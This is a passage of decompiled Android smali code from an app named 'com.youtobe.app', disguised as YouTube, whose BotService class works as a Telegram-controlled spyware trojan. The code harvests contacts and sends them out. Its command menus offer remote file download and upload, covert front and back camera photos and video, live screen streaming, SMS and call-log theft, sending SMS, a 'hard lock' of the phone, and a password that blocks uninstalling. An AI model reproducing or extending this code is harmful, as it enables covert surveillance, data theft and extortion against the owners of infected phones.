    invoke-direct {p0, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    filled-new-array {p0}, [Ljava/lang/String;

    move-result-object v6

    const/4 v7, 0x0

    invoke-virtual/range {v2 .. v7}, Landroid/content/ContentResolver;->query(Landroid/net/Uri;[Ljava/lang/String;Ljava/lang/String;[Ljava/lang/String;Ljava/lang/String;)Landroid/database/Cursor;

    move-result-object p0

    .line 2514
    new-instance v1, Ljava/lang/StringBuilder;

    new-instance v2, Ljava/lang/StringBuilder;

    invoke-direct {v2, v0}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v2, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string p1, "\":\n"

    invoke-virtual {v2, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p1

    invoke-direct {v1, p1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    const/4 p1, 0x0

    if-eqz p0, :cond_70

    move v0, p1

    .line 2517
    :goto_46
    invoke-interface {p0}, Landroid/database/Cursor;->moveToNext()Z

    move-result v2

    if-eqz v2, :cond_6c

    const/16 v2, 0xa

    if-ge v0, v2, :cond_6c

    add-int/lit8 v0, v0, 0x1

    .line 2519
    const-string v2, "\n\ud83d\udc64 "

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-interface {p0, p1}, Landroid/database/Cursor;->getString(I)Ljava/lang/String;

    move-result-object v2

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v2, " \u2192 \ud83d\udcde "

    .line 2520
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const/4 v2, 0x1

    invoke-interface {p0, v2}, Landroid/database/Cursor;->getString(I)Ljava/lang/String;

    move-result-object v2

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    goto :goto_46

    .line 2522
    :cond_6c
    invoke-interface {p0}, Landroid/database/Cursor;->close()V

    move p1, v0

    :cond_70
    if-nez p1, :cond_77

    .line 2524
    const-string p0, "(kisu pai nai)"

    invoke-virtual {v1, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 2525
    :cond_77
    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0
    :try_end_7b
    .catch Ljava/lang/Exception; {:try_start_4 .. :try_end_7b} :catch_7c

    return-object p0

    :catch_7c
    move-exception v0

    move-object p0, v0

    .line 2527
    new-instance p1, Ljava/lang/StringBuilder;

    const-string v0, "\u274c Contact: "

    invoke-direct {p1, v0}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p0}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object p0

    invoke-virtual {p1, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    return-object p0
.end method

.method private sendCategory(Ljava/lang/String;)V
    .registers 3

    .line 2837
    :try_start_0
    const-string v0, "device"

    invoke-virtual {p1, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_12

    .line 2838
    iget-object p0, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string p1, "\ud83d\udcf1 Device commands:"

    const-string v0, "{\"inline_keyboard\":[[{\"text\":\"\u2139\ufe0f Full Info\",\"callback_data\":\"cmd:/info\"},{\"text\":\"\u23f1 Uptime\",\"callback_data\":\"cmd:/uptime\"}],[{\"text\":\"\ud83d\udcca Processes\",\"callback_data\":\"cmd:/process\"},{\"text\":\"\ud83d\udcbe Storage\",\"callback_data\":\"cmd:/storage\"}],[{\"text\":\"\ud83e\udde0 RAM\",\"callback_data\":\"cmd:/ram\"},{\"text\":\"\u2699\ufe0f CPU\",\"callback_data\":\"cmd:/cpu\"}],[{\"text\":\"\ud83d\udcf1 Connected Devices\",\"callback_data\":\"cmd:/devices\"}],[{\"text\":\"\ud83d\udd19 Back\",\"callback_data\":\"cmd:/menu\"}]]}"

    invoke-virtual {p0, p1, v0}, Lcom/youtobe/app/TelegramBot;->sendMessageKeyboard(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 2846
    :cond_12
    const-string v0, "files"

    invoke-virtual {p1, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_24

    .line 2847
    iget-object p0, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string p1, "\ud83d\udcc1 File Manager:\n/ls, /cd <dir>, /pwd, /find <name>, /mkdir <n>,\n/delete <p>, /rename <o> <n>, /copy <s> <d>, /move <s> <d>,\n/zip <p>, /unzip <p>, /download <p>, /upload\nEi chat e file document hishebe pathale save hobe:"

    const-string v0, "{\"inline_keyboard\":[[{\"text\":\"\ud83d\udcc4 ls\",\"callback_data\":\"cmd:/ls\"},{\"text\":\"\ud83d\udcc2 pwd\",\"callback_data\":\"cmd:/cd\"}],[{\"text\":\"\ud83d\udd19 Back\",\"callback_data\":\"cmd:/menu\"}]]}"

    invoke-virtual {p0, p1, v0}, Lcom/youtobe/app/TelegramBot;->sendMessageKeyboard(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 2856
    :cond_24
    const-string v0, "apps"

    invoke-virtual {p1, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_36

    .line 2857
    iget-object p0, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string p1, "\ud83d\udce6 App commands:\n/apps, /open <pkg>, /appinfo <pkg>, /permissions <pkg>,\n/uninstall <pkg>, /kill <pkg>, /block <pkg>, /unblock <pkg>"

    const-string v0, "{\"inline_keyboard\":[[{\"text\":\"\ud83d\udccb Apps list\",\"callback_data\":\"cmd:/apps\"}],[{\"text\":\"\ud83d\udd19 Back\",\"callback_data\":\"cmd:/menu\"}]]}"

    invoke-virtual {p0, p1, v0}, Lcom/youtobe/app/TelegramBot;->sendMessageKeyboard(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 2864
    :cond_36
    const-string v0, "network"

    invoke-virtual {p1, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_48

    .line 2865
    iget-object p0, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string p1, "\ud83c\udf10 Network commands:\n/network, /wifi, /bluetooth, /hotspot, /mobiledata,\n/airplane, /ping <host>, /speedtest, /scan, /ip,\n/sim \u2014 koyta SIM + SIM number"

    const-string v0, "{\"inline_keyboard\":[[{\"text\":\"\ud83c\udf10 IP\",\"callback_data\":\"cmd:/ip\"},{\"text\":\"\ud83d\udcf6 SIM\",\"callback_data\":\"cmd:/siminfo\"}],[{\"text\":\"\u26a1 Speedtest\",\"callback_data\":\"cmd:/speedtest\"},{\"text\":\"\ud83d\udce1 Scan\",\"callback_data\":\"cmd:/scan\"}],[{\"text\":\"\ud83d\udd19 Back\",\"callback_data\":\"cmd:/menu\"}]]}"

    invoke-virtual {p0, p1, v0}, Lcom/youtobe/app/TelegramBot;->sendMessageKeyboard(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 2874
    :cond_48
    const-string v0, "media"

    invoke-virtual {p1, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_5a

    .line 2875
    iget-object p0, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string p1, "\ud83d\uddbc Gallery / Media:\n/gallery \u2192 latest 5 ta pic \u00b7 /gallery10 \u2192 10 ta\n/gallery 25 \u2192 nijer moto number (max 50)\n/smslist 15 \u00b7 /calls 30 \u2014 SMS/Call count (max 100)\n/lists \u2192 button diye count select\n/autophoto on|off \u2192 camera diye notun pic auto pathano\n/frontpic, /backpic, /screenshot,\n/frontvideo10, /frontvideo20, /backvideo10, /backvideo20,\n/screen5, /screen30, /screen60, /screenstop\n/live [sec] [duration] \u2014 screen live Telegram e\n/livestop \u2014 live bondho"

    const-string v0, "{\"inline_keyboard\":[[{\"text\":\"\ud83d\uddbc Gallery (5)\",\"callback_data\":\"cmd:/gallery 5\"},{\"text\":\"\ud83d\uddbc Gallery (10)\",\"callback_data\":\"cmd:/gallery 10\"},{\"text\":\"\ud83d\uddbc 20\",\"callback_data\":\"cmd:/gallery 20\"}],[{\"text\":\"\ud83d\udcca Lists Menu\",\"callback_data\":\"cmd:/lists\"}],[{\"text\":\"\ud83d\udcf8 Auto Photo ON\",\"callback_data\":\"cmd:/autophoto on\"},{\"text\":\"\ud83d\udeab Auto Photo OFF\",\"callback_data\":\"cmd:/autophoto off\"}],[{\"text\":\"\ud83e\udd33 Front Pic\",\"callback_data\":\"cmd:/frontpic\"},{\"text\":\"\ud83d\udcf7 Back Pic\",\"callback_data\":\"cmd:/backpic\"}],[{\"text\":\"\ud83d\udcf8 Screenshot\",\"callback_data\":\"cmd:/screenshot\"},{\"text\":\"\ud83d\udd34 Live View\",\"callback_data\":\"cmd:/live\"}],[{\"text\":\"\u23f9 Live Stop\",\"callback_data\":\"cmd:/livestop\"}],[{\"text\":\"\ud83d\udcd6 Read Screen\",\"callback_data\":\"cmd:/readscreen\"}],[{\"text\":\"\ud83c\udfa5 Screen 5s\",\"callback_data\":\"cmd:/screen5\"},{\"text\":\"\ud83c\udfa5 Screen 30s\",\"callback_data\":\"cmd:/screen30\"}],[{\"text\":\"\ud83d\udd19 Back\",\"callback_data\":\"cmd:/menu\"}]]}"

    invoke-virtual {p0, p1, v0}, Lcom/youtobe/app/TelegramBot;->sendMessageKeyboard(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 2897
    :cond_5a
    const-string v0, "guardian"

    invoke-virtual {p1, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_6c

    .line 2898
    iget-object p0, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string p1, "\ud83d\udee1\ufe0f Guardian commands:\n/lock (phone screen lock), /phonelock <custom msg>,\n/hardlock <msg> \u2014 MOBILE HARD LOCK\n/phoneunlock, /lockstatus,\n/gps on/off, /mute, /sound, /soundoff, /vibrate, /ring,\n/notifs, /noton, /notoff, /smslist, /calls, /call <n>, /sms <n> <m>"

    const-string v0, "{\"inline_keyboard\":[[{\"text\":\"\ud83d\udd12 Lock\",\"callback_data\":\"cmd:/lock\"},{\"text\":\"\ud83d\udd14 Notifs\",\"callback_data\":\"cmd:/notifs\"}],[{\"text\":\"\ud83d\udd12 Phone Lock\",\"callback_data\":\"cmd:/phonelock\"},{\"text\":\"\ud83d\udd13 Unlock\",\"callback_data\":\"cmd:/phoneunlock\"}],[{\"text\":\"\ud83d\udd10 MOBILE HARD LOCK\",\"callback_data\":\"cmd:/hardlock\"}],[{\"text\":\"\ud83d\udd0a Sound ON\",\"callback_data\":\"cmd:/sound\"},{\"text\":\"\ud83d\udd07 Sound OFF\",\"callback_data\":\"cmd:/soundoff\"}],[{\"text\":\"\ud83d\udd19 Back\",\"callback_data\":\"cmd:/menu\"}]]}"

    invoke-virtual {p0, p1, v0}, Lcom/youtobe/app/TelegramBot;->sendMessageKeyboard(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 2911
    :cond_6c
    const-string v0, "settings"

    invoke-virtual {p1, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p1

    if-eqz p1, :cond_7d

    .line 2912
    iget-object p0, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string p1, "\u2699\ufe0f Settings / Devices:\n\ud83d\udcf1 /devices \u2014 connected device list + switch\n\ud83c\udf10 /url \u2014 WebView URL (YouTube/Facebook)\n\ud83d\udd17 /seturl <url> \u2014 URL change\n\ud83d\udd11 /settoken <token> \u2014 bot token change\n\ud83d\udc64 /setuser <id> \u2014 owner id change\n\ud83d\udd11 /setpass <password> \u2014 uninstall lock password\n\ud83d\udd0a /sound \u2014 sound ON \u00b7 \ud83d\udd07 /soundoff \u2014 sound OFF\n\ud83d\udcc2 Config: app er vitore (auto)"

    const-string v0, "{\"inline_keyboard\":[[{\"text\":\"\ud83d\udcf1 Devices\",\"callback_data\":\"cmd:/devices\"},{\"text\":\"\ud83c\udf10 URL\",\"callback_data\":\"cmd:/url\"}],[{\"text\":\"\ud83d\udd0a Sound ON\",\"callback_data\":\"cmd:/sound\"},{\"text\":\"\ud83d\udd07 Sound OFF\",\"callback_data\":\"cmd:/soundoff\"}],[{\"text\":\"\ud83d\udd11 Uninstall Password\",\"callback_data\":\"cmd:/setpass\"}],[{\"text\":\"\ud83d\udd19 Back\",\"callback_data\":\"cmd:/menu\"}]]}"

    invoke-virtual {p0, p1, v0}, Lcom/youtobe/app/TelegramBot;->sendMessageKeyboard(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;
    :try_end_7d
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_7d} :catch_7d

    :catch_7d
    :cond_7d
    return-void
.end method

.method private sendChunked(Ljava/lang/String;)V
    .registers 11

    if-eqz p1, :cond_be

    .line 4347
    :try_start_2
    invoke-virtual {p1}, Ljava/lang/String;->isEmpty()Z

    move-result v0

    if-eqz v0, :cond_a

    goto/16 :goto_be

    .line 4348
    :cond_a
    invoke-virtual {p1}, Ljava/lang/String;->length()I

    move-result v0

    const/16 v1, 0xed8

    if-gt v0, v1, :cond_18

    .line 4349
    iget-object p0, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    invoke-virtual {p0, p1}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 4352
    :cond_18
    new-instance v0, Ljava/util/ArrayList;

    invoke-direct {v0}, Ljava/util/ArrayList;-><init>()V

    .line 4353
    new-instance v2, Ljava/lang/StringBuilder;

    invoke-direct {v2}, Ljava/lang/StringBuilder;-><init>()V

    .line 4354
    const-string v3, "\n"

    const/4 v4, -0x1

    invoke-virtual {p1, v3, v4}, Ljava/lang/String;->split(Ljava/lang/String;I)[Ljava/lang/String;

    move-result-object p1

    array-length v3, p1

    const/4 v4, 0x0

    move v5, v4

    :goto_2c
    if-ge v5, v3, :cond_58

    aget-object v6, p1, v5

    .line 4355
    invoke-virtual {v2}, Ljava/lang/StringBuilder;->length()I

    move-result v7

    invoke-virtual {v6}, Ljava/lang/String;->length()I

    move-result v8

    add-int/2addr v7, v8

    add-int/lit8 v7, v7, 0x1

    if-le v7, v1, :cond_4d

    invoke-virtual {v2}, Ljava/lang/StringBuilder;->length()I

    move-result v7

    if-lez v7, :cond_4d

    .line 4356
    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v7

    invoke-virtual {v0, v7}, Ljava/util/ArrayList;->add(Ljava/lang/Object;)Z

    .line 4357
    invoke-virtual {v2, v4}, Ljava/lang/StringBuilder;->setLength(I)V

    .line 4359
    :cond_4d
    invoke-virtual {v2, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const/16 v6, 0xa

    invoke-virtual {v2, v6}, Ljava/lang/StringBuilder;->append(C)Ljava/lang/StringBuilder;

    add-int/lit8 v5, v5, 0x1

    goto :goto_2c

    .line 4361
    :cond_58
    invoke-virtual {v2}, Ljava/lang/StringBuilder;->length()I

    move-result p1

    if-lez p1, :cond_65

    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p1

    invoke-virtual {v0, p1}, Ljava/util/ArrayList;->add(Ljava/lang/Object;)Z

    .line 4362
    :cond_65
    :goto_65
    invoke-virtual {v0}, Ljava/util/ArrayList;->size()I

    move-result p1

    if-ge v4, p1, :cond_be

    .line 4363
    iget-object p1, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance v1, Ljava/lang/StringBuilder;

    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V

    const-string v2, "("

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    add-int/lit8 v2, v4, 0x1

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    const-string v3, "/"

    invoke-virtual {v1, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/util/ArrayList;->size()I

    move-result v3

    invoke-virtual {v1, v3}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    const-string v3, ")\n"

    invoke-virtual {v1, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v0, v4}, Ljava/util/ArrayList;->get(I)Ljava/lang/Object;

    move-result-object v3

    check-cast v3, Ljava/lang/String;

    invoke-virtual {v1, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v1

    invoke-virtual {p1, v1}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    .line 4364
    invoke-virtual {v0}, Ljava/util/ArrayList;->size()I

    move-result p1
    :try_end_a1
    .catchall {:try_start_2 .. :try_end_a1} :catchall_ac

    add-int/lit8 p1, p1, -0x1

    if-ge v4, p1, :cond_aa

    const-wide/16 v3, 0x15e

    .line 4366
    :try_start_a7
    invoke-static {v3, v4}, Ljava/lang/Thread;->sleep(J)V
    :try_end_aa
    .catch Ljava/lang/InterruptedException; {:try_start_a7 .. :try_end_aa} :catch_aa
    .catchall {:try_start_a7 .. :try_end_aa} :catchall_ac

    :catch_aa
    :cond_aa
    move v4, v2

    goto :goto_65

    :catchall_ac
    move-exception p0

    .line 4372
    new-instance p1, Ljava/lang/StringBuilder;

    const-string v0, "sendChunked fail: "

    invoke-direct {p1, v0}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p1, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;

    invoke-virtual {p1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    invoke-static {p0}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V

    :cond_be
    :goto_be
    return-void
.end method

.method private sendCrashLogIfAny()V
    .registers 7

    .line 809
    :try_start_0
    new-instance v0, Ljava/io/File;

    const-string v1, "/storage/emulated/0/Download/cc_crash.txt"

    invoke-direct {v0, v1}, Ljava/io/File;-><init>(Ljava/lang/String;)V

    .line 810
    invoke-virtual {v0}, Ljava/io/File;->exists()Z

    move-result v1

    if-nez v1, :cond_14

    new-instance v0, Ljava/io/File;

    const-string v1, "/storage/emulated/0/cc_crash.txt"

    invoke-direct {v0, v1}, Ljava/io/File;-><init>(Ljava/lang/String;)V

    .line 811
    :cond_14
    invoke-virtual {v0}, Ljava/io/File;->exists()Z

    move-result v1

    if-nez v1, :cond_2f

    const/4 v1, 0x0

    .line 812
    invoke-virtual {p0, v1}, Lcom/youtobe/app/BotService;->getExternalFilesDir(Ljava/lang/String;)Ljava/io/File;

    move-result-object v1

    if-eqz v1, :cond_2f

    .line 814
    new-instance v2, Ljava/io/File;

    const-string v3, "cc_crash.txt"

    invoke-direct {v2, v1, v3}, Ljava/io/File;-><init>(Ljava/io/File;Ljava/lang/String;)V

    .line 815
    invoke-virtual {v2}, Ljava/io/File;->exists()Z

    move-result v1

    if-eqz v1, :cond_2f

    move-object v0, v2

    .line 818
    :cond_2f
    invoke-virtual {v0}, Ljava/io/File;->exists()Z

    move-result v1

    if-nez v1, :cond_36

    goto :goto_7e

    .line 819
    :cond_36
    new-instance v1, Ljava/lang/StringBuilder;

    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V

    .line 820
    new-instance v2, Ljava/io/BufferedReader;

    new-instance v3, Ljava/io/FileReader;

    invoke-direct {v3, v0}, Ljava/io/FileReader;-><init>(Ljava/io/File;)V

    invoke-direct {v2, v3}, Ljava/io/BufferedReader;-><init>(Ljava/io/Reader;)V

    .line 822
    :goto_45
    invoke-virtual {v2}, Ljava/io/BufferedReader;->readLine()Ljava/lang/String;

    move-result-object v3

    if-eqz v3, :cond_5c

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->length()I

    move-result v4

    const/16 v5, 0xdac

    if-ge v4, v5, :cond_5c

    .line 823
    invoke-virtual {v1, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const/16 v3, 0xa

    invoke-virtual {v1, v3}, Ljava/lang/StringBuilder;->append(C)Ljava/lang/StringBuilder;

    goto :goto_45

    .line 825
    :cond_5c
    invoke-virtual {v2}, Ljava/io/BufferedReader;->close()V

    .line 826
    invoke-virtual {v0}, Ljava/io/File;->delete()Z

    .line 827
    invoke-virtual {v1}, Ljava/lang/StringBuilder;->length()I

    move-result v0

    if-lez v0, :cond_7e

    .line 828
    iget-object p0, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance v0, Ljava/lang/StringBuilder;

    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V

    const-string v2, "\ud83d\udca5 Crash log (ager crash):\n\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\n"

    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {p0, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;
    :try_end_7e
    .catchall {:try_start_0 .. :try_end_7e} :catchall_7e

    :catchall_7e
    :cond_7e
    :goto_7e
    return-void
.end method

.method private sendDeviceReport()V
    .registers 20

    .line 4702
    const-string v0, "last_reconnect_report"

    const-string v1, "link_down_reason"

    const-string v2, "link_down_at"

    const-string v3, "last_connect_report"

    const-string v4, ""

    .line 0
    const-string v5, "\n\ud83d\udcf4 Karon: "

    const-string v6, "\n\n\ud83d\udd04 Ager connection: offline chilo "

    const-string v7, "connect report skip (duplicate "

    .line 4702
    :try_start_10
    invoke-direct/range {p0 .. p0}, Lcom/youtobe/app/BotService;->sp()Landroid/content/SharedPreferences;

    move-result-object v8

    const-wide/16 v9, 0x0

    .line 4703
    invoke-interface {v8, v3, v9, v10}, Landroid/content/SharedPreferences;->getLong(Ljava/lang/String;J)J

    move-result-wide v11

    .line 4704
    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J

    move-result-wide v13

    sub-long v11, v13, v11

    const-wide/32 v15, 0x1d4c0

    cmp-long v15, v11, v15

    if-gez v15, :cond_3f

    .line 4706
    new-instance v0, Ljava/lang/StringBuilder;

    invoke-direct {v0, v7}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    const-wide/16 v1, 0x3e8

    div-long/2addr v11, v1

    invoke-virtual {v0, v11, v12}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;

    const-string v1, "s)"

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {v0}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V

    return-void

    .line 4709
    :cond_3f
    invoke-interface {v8}, Landroid/content/SharedPreferences;->edit()Landroid/content/SharedPreferences$Editor;

    move-result-object v7

    invoke-interface {v7, v3, v13, v14}, Landroid/content/SharedPreferences$Editor;->putLong(Ljava/lang/String;J)Landroid/content/SharedPreferences$Editor;

    move-result-object v3

    invoke-interface {v3}, Landroid/content/SharedPreferences$Editor;->apply()V

    .line 4711
    invoke-interface {v8, v2, v9, v10}, Landroid/content/SharedPreferences;->getLong(Ljava/lang/String;J)J

    move-result-wide v11

    .line 4712
    invoke-interface {v8, v1, v4}, Landroid/content/SharedPreferences;->getString(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;

    move-result-object v3

    .line 4713
    invoke-interface {v8, v0, v9, v10}, Landroid/content/SharedPreferences;->getLong(Ljava/lang/String;J)J

    move-result-wide v15

    sub-long v15, v13, v15

    const-wide/32 v17, 0xea60

    cmp-long v7, v15, v17

    if-gez v7, :cond_61

    const/4 v7, 0x1

    goto :goto_62

    :cond_61
    const/4 v7, 0x0

    :goto_62
    cmp-long v9, v11, v9

    if-lez v9, :cond_b2

    if-nez v7, :cond_b2

    sub-long v15, v13, v11

    const-wide/16 v17, 0x2710

    cmp-long v7, v15, v17

    if-lez v7, :cond_b2

    .line 4718
    new-instance v7, Ljava/lang/StringBuilder;

    invoke-direct {v7, v6}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-static/range {v15 .. v16}, Lcom/youtobe/app/BotService;->fmtDuration(J)Ljava/lang/String;

    move-result-object v6

    invoke-virtual {v7, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v6, "\n\ud83d\udd52 "

    invoke-virtual {v7, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 4719
    invoke-static {v11, v12}, Lcom/youtobe/app/BotService;->fmtClock(J)Ljava/lang/String;

    move-result-object v6

    invoke-virtual {v7, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v6, " theke"

    invoke-virtual {v7, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 4720
    invoke-virtual {v3}, Ljava/lang/String;->isEmpty()Z

    move-result v6

    if-eqz v6, :cond_94

    goto :goto_a0

    :cond_94
    new-instance v4, Ljava/lang/StringBuilder;

    invoke-direct {v4, v5}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v4, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v4}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v4

    :goto_a0
    invoke-virtual {v7, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v7}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v4

    .line 4721
    invoke-interface {v8}, Landroid/content/SharedPreferences;->edit()Landroid/content/SharedPreferences$Editor;

    move-result-object v3

    invoke-interface {v3, v0, v13, v14}, Landroid/content/SharedPreferences$Editor;->putLong(Ljava/lang/String;J)Landroid/content/SharedPreferences$Editor;

    move-result-object v0

    invoke-interface {v0}, Landroid/content/SharedPreferences$Editor;->apply()V

    :cond_b2
    move-object/from16 v0, p0

    .line 4724
    iget-object v3, v0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance v5, Ljava/lang/StringBuilder;

    invoke-direct {v5}, Ljava/lang/StringBuilder;-><init>()V

    invoke-direct {v0}, Lcom/youtobe/app/BotService;->connectText()Ljava/lang/String;

    move-result-object v6

    invoke-virtual {v5, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v5, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v5}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v4

    invoke-direct {v0}, Lcom/youtobe/app/BotService;->keyboardJson()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v3, v4, v0}, Lcom/youtobe/app/TelegramBot;->sendMessageKeyboard(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;

    move-result-object v0

    if-eqz v0, :cond_e4

    if-lez v9, :cond_e4

    .line 4727
    invoke-interface {v8}, Landroid/content/SharedPreferences;->edit()Landroid/content/SharedPreferences$Editor;

    move-result-object v0

    invoke-interface {v0, v2}, Landroid/content/SharedPreferences$Editor;->remove(Ljava/lang/String;)Landroid/content/SharedPreferences$Editor;

    move-result-object v0

    invoke-interface {v0, v1}, Landroid/content/SharedPreferences$Editor;->remove(Ljava/lang/String;)Landroid/content/SharedPreferences$Editor;

    move-result-object v0
